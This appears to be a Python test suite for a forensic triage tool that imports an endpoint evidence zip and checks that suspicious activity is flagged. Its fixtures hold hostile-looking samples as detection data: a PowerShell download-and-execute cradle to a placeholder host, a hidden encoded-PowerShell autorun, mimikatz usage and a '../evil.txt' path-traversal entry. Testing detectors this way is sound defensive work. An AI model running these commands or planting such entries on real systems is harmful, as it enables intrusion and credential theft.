"""Endpoint Activity: forensic collector zip import, browser history, traffic route, and the imported-log view."""
import io
import json
import sqlite3
import sys
import time
import unittest
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent))

import activity  # noqa: E402
import evtx_writer  # noqa: E402
from test_security import ServerCase  # noqa: E402

TRACE = """===== tracert 10.0.0.1 =====
Tracing route to 10.0.0.1 over a maximum of 12 hops
  1    <1 ms    <1 ms    <1 ms  10.0.0.1
Trace complete.
===== tracert 8.8.8.8 =====
  1     1 ms     1 ms     1 ms  10.0.0.1
  2     *        *        *     Request timed out.
  3    12 ms    11 ms    13 ms  203.0.113.9
"""


def chrome_history():
    p = Path(activity.config_store.DATA_DIR) / "History.tmp"
    p.parent.mkdir(parents=True, exist_ok=True)
    c = sqlite3.connect(str(p))
    c.executescript("""CREATE TABLE urls(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER);
        CREATE TABLE downloads(id INTEGER PRIMARY KEY, target_path TEXT, start_time INTEGER, total_bytes INTEGER, tab_url TEXT, referrer TEXT,
            mime_type TEXT, danger_type INTEGER);
        CREATE TABLE downloads_url_chains(id INTEGER, chain_index INTEGER, url TEXT);""")
    t = 13_400_000_000_000_000          # microseconds since 1601 (2025)
    c.execute("INSERT INTO urls VALUES (1, 'https://anydesk.com/en/downloads', 'AnyDesk download', 3, ?)", (t,))
    c.execute("INSERT INTO urls VALUES (2, 'https://mail.example.org/inbox', 'Inbox', 40, ?)", (t - 10**9,))
    c.execute("INSERT INTO downloads VALUES (1, 'C:\\Users\\ravi\\Downloads\\AnyDesk.exe', ?, 5000000, 'https://anydesk.com/en/downloads', '', "
              "'application/octet-stream', 0)", (t + 5,))
    c.execute("INSERT INTO downloads_url_chains VALUES (1, 0, 'https://download.anydesk.com/AnyDesk.exe')")
    c.commit()
    c.close()
    data = p.read_bytes()
    p.unlink()
    return data


def make_collection(evtx_bytes=None):
    host = "TESTPC01"
    files = {
        "manifest.json": {"tool": "TG forensic collector", "format": "tg-collection/1", "version": "1.0.0", "hostname": host,
                          "case_ref": "INC-7", "examiner": "SOC\\analyst", "started_utc": "2026-12-20T10:00:00Z", "admin": True,
                          "files": [{"path": "system\\systeminfo.json", "bytes": 10, "sha256": "AA"}], "errors": []},
        "system/systeminfo.json": {"hostname": host, "os": "Microsoft Windows 11 Pro", "version": "10.0.22631", "timezone": "India Standard Time",
                                   "last_boot": "/Date(1766224800000)/"},
        "system/domain.json": {"part_of_domain": True, "domain": "corp.example", "state": "Domain joined", "role": "Member workstation",
                               "logon_server": "\\\\DC01"},
        "software/installed.json": [{"name": "AnyDesk", "version": "9.0", "install_date": "20261219", "scope": "machine"},
                                    {"name": "Microsoft Edge", "version": "131", "install_date": "20261101", "scope": "machine"}],
        "software/install_history.json": [{"time": "2026-12-19T09:00:00Z", "action": "installed", "event_id": 11707,
                                           "message": "Product: AnyDesk -- Installation completed successfully."},
                                          {"time": "2026-12-19T09:30:00Z", "action": "uninstalled", "event_id": 1034,
                                           "message": "Windows Installer removed the product. Product Name: Old VPN"}],
        "activity/downloads.json": [{"user": "ravi", "file": "C:\\Users\\ravi\\Downloads\\invoice.zip", "name": "invoice.zip", "bytes": 1200,
                                     "created": "2026-12-19T08:55:00Z", "zone": "3", "url": "https://files.example.net/invoice.zip"}],
        "activity/prefetch.json": [{"program": "ANYDESK.EXE", "first_run": "2026-12-19T09:01:00Z", "last_run": "2026-12-19T11:00:00Z"}],
        "activity/userassist.json": {"sid": "S-1-5-21-1", "program": "C:\\Tools\\mimikatz.exe", "run_count": 2, "last_run": "2026-12-19T12:00:00Z"},
        "network/connections.json": [
            {"proto": "TCP", "local": "10.0.0.5:50111", "remote": "198.51.100.20:443", "remote_ip": "198.51.100.20", "state": "Established",
             "process": "AnyDesk", "pid": 400},
            {"proto": "TCP", "local": "10.0.0.5:50112", "remote": "10.0.0.10:445", "remote_ip": "10.0.0.10", "state": "Established", "process": "System"}],
        "network/routes.json": [{"destination": "0.0.0.0/0", "next_hop": "10.0.0.1", "interface": "Ethernet"},
                                {"destination": "0.0.0.0/0", "next_hop": "192.168.43.1", "interface": "Wi-Fi"}],
        "network/interfaces.json": {"interface": "Ethernet", "ipv4": ["10.0.0.5/24"], "gateway": ["10.0.0.1"], "dns": ["10.0.0.10"]},
        "software/autoruns.json": [{"key": "HKCU Run", "name": "updater", "command": "powershell -w hidden -enc SQBFAFgA"}],
        "system/defender_status.json": {"RealTimeProtectionEnabled": False},
        "eventlogs/index.json": [],
    }
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for k, v in files.items():
            z.writestr(k.replace("/", "\\") if k == "never" else k, ("\ufeff" if k.endswith("domain.json") else "") + json.dumps(v))
        z.writestr("network/traceroute.txt", TRACE)
        z.writestr("network/hosts.txt", "# sample\n203.0.113.66 update.microsoft.com\n")
        z.writestr("activity/powershell_history_ravi.txt", "Get-Process\nIEX (New-Object Net.WebClient).DownloadString('http://x/a')\n")
        z.writestr("browsers/ravi/Chrome/Default/History", chrome_history())
        if evtx_bytes:
            z.writestr("eventlogs\\Application.evtx", evtx_bytes)          # .NET Framework zip: backslash names
        z.writestr("../evil.txt", "x")
    return buf.getvalue()


class ActivityTests(ServerCase):
    CFG = {"monitor_enabled": False, "auto_hunt_on_import": False}

    def wait(self, cid):
        for _ in range(300):
            c = json.loads(self.raw("GET", f"/api/activity/collection?id={cid}")[1])
            if c["status"] != "running":
                return c
            time.sleep(0.2)
        self.fail("import did not finish")

    def test_collection_import_and_summary(self):
        p = Path(self.tmp) / "app.evtx"
        evtx_writer.write(p, [
            evtx_writer.ev("11707", "Application", "TESTPC01", "2026-12-19T09:00:00Z", provider="MsiInstaller", Data="Product: AnyDesk -- Installation completed successfully."),
            evtx_writer.ev("7045", "System", "TESTPC01", "2026-12-19T09:00:05Z", provider="Service Control Manager", ServiceName="AnyDesk",
                           ImagePath="C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe --service"),
            evtx_writer.ev("4688", "Security", "TESTPC01", "2026-12-19T12:00:00Z", NewProcessName="C:\\Tools\\mimikatz.exe",
                           CommandLine="mimikatz.exe privilege::debug", SubjectUserName="ravi"),
        ])
        zbytes = make_collection(p.read_bytes())
        code, data, _ = self.raw("POST", "/api/upload/collection?name=TESTPC01.zip", zbytes,
                                 {"Content-Type": "application/octet-stream"})
        self.assertEqual(code, 200, data)
        # the same .zip again overwrites the earlier import (and its EVTX case)
        first = json.loads(data)["id"]
        self.wait(first)
        code2, data2, _ = self.raw("POST", "/api/upload/collection?name=TESTPC01.zip", zbytes,   # identical bytes
                                   {"Content-Type": "application/octet-stream"})
        self.assertEqual(code2, 200, data2)
        self.assertEqual(json.loads(data2)["replaced"], 1)
        self.assertEqual(self.raw("GET", f"/api/activity/collection?id={first}")[0], 404)
        data = data2
        c = self.wait(json.loads(data)["id"])
        self.assertEqual(c["status"], "done", c.get("error"))
        s = c["summary"]
        o = s["overview"]
        # Collected Evidence Report: findings P1 first, viewable in the portal, downloadable by an administrator
        import collection_report
        pri = collection_report.prioritised(s)
        self.assertEqual([x["priority"] for x in pri], sorted(x["priority"] for x in pri))
        self.assertEqual(pri[0]["priority"], "P1")
        self.assertTrue(all(x["action"] for x in pri))
        code_v, data_v, _ = self.raw("GET", f"/api/activity/report?id={c['id']}&format=view")
        self.assertEqual(code_v, 200, data_v)
        view = json.loads(data_v)
        self.assertEqual(view["chapters"][0]["title"], "Priorities at a glance")
        self.assertIn("Chain of custody", [ch["title"] for ch in view["chapters"]])
        for fmt, magic in (("md", b"**"), ("html", b"<!doctype html")):
            code_r, body_r, resp = self.raw("GET", f"/api/activity/report?id={c['id']}&format={fmt}")
            self.assertEqual(code_r, 200, body_r[:200])
            self.assertTrue(body_r.lstrip().lower().startswith(magic.lower()), body_r[:40])
            self.assertIn('attachment; filename="Evidence_Report_TESTPC01', resp.getheader("Content-Disposition"))
        self.assertEqual(self.raw("GET", "/api/activity/report?id=nope&format=md")[0], 404)
        self.assertEqual((o["hostname"], o["domain_state"], o["domain"], o["case_ref"]), ("TESTPC01", "Domain joined", "corp.example", "INC-7"))
        self.assertEqual(o["last_boot"], "2025-12-20T10:00:00Z")                       # /Date(ms)/ from PowerShell 5.1
        self.assertEqual(s["installed"][0]["tag"], "remote access tool")
        self.assertEqual(s["uninstalled"][0]["action"], "uninstalled")
        urls = {d["url"] for d in s["downloads"]}
        self.assertIn("https://download.anydesk.com/AnyDesk.exe", urls)                 # Chrome download chain
        self.assertIn("https://files.example.net/invoice.zip", urls)                     # Zone.Identifier
        self.assertEqual(s["browser"]["visits"][0]["site"], "anydesk.com")
        self.assertTrue(any(u["tag"] == "tool" for u in s["used"] if "tag" in u))
        cls = {x["remote"]: x["class"] for x in s["network"]["connections"]}
        self.assertEqual((cls["198.51.100.20:443"], cls["10.0.0.10:445"]), ("external", "private"))
        tr = s["network"]["traceroute"]
        self.assertEqual([t["target"] for t in tr], ["10.0.0.1", "8.8.8.8"])
        self.assertEqual([h["ip"] for h in tr[1]["hops"]], ["10.0.0.1", "*", "203.0.113.9"])
        text = " ".join(f["text"] for f in s["flags"])
        for want in ("AnyDesk", "default routes", "hosts file", "PowerShell", "real-time protection is OFF", "Autorun updater"):
            self.assertIn(want, text)
        self.assertTrue(s["timeline"])
        self.assertTrue(any("unsafe path" in e for e in s["extract_errors"]))          # ../evil.txt refused
        self.assertFalse((Path(activity.config_store.DATA_DIR) / "collections" / "evil.txt").exists())
        # the .evtx became an EVTX forensic case and the events are in the hunting store
        self.assertTrue(c.get("evtx_case"), c.get("evtx_error"))
        logs = json.loads(self.raw("GET", "/api/activity/logs?host=TESTPC01")[1])
        sec = logs["sections"]
        self.assertTrue(any(r["event_id"] == "7045" and r.get("tag") == "remote access tool" for r in sec["installed"]))
        self.assertTrue(any("mimikatz" in r["process"].lower() and r.get("tag") == "tool" for r in sec["used"]))
        # list and delete
        self.assertEqual(len(json.loads(self.raw("GET", "/api/activity/collections")[1])["collections"]), 1)
        self.assertEqual(self.raw("POST", "/api/activity/delete", json.dumps({"id": c["id"]}).encode(), {"Content-Type": "application/json"})[0], 200)

    def test_rejects_non_collection(self):
        code, data, _ = self.raw("POST", "/api/upload/collection?name=x.zip", b"hello world", {"Content-Type": "application/octet-stream"})
        self.assertEqual(code, 400)
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("readme.txt", "no manifest")
        code, data, _ = self.raw("POST", "/api/upload/collection?name=y.zip", buf.getvalue(), {"Content-Type": "application/octet-stream"})
        c = self.wait(json.loads(data)["id"])
        self.assertEqual(c["status"], "error")
        self.assertIn("manifest", c["error"])

    def test_collector_files_admin_download(self):
        info = json.loads(self.raw("GET", "/api/activity/collections")[1])["collector"]
        self.assertIsNotNone(info["ps1"])
        code, body, r = self.raw("GET", "/api/activity/collector?file=ps1")
        self.assertEqual(code, 200)                                  # local owner = administrator
        self.assertIn(b"TG forensic collector", body)
        self.assertIn("TG-Collect.ps1", r.getheader("Content-Disposition"))

    def test_bad_id(self):
        self.assertIn(self.raw("GET", "/api/activity/collection?id=../../etc")[0], (400, 404))


if __name__ == "__main__":
    unittest.main()
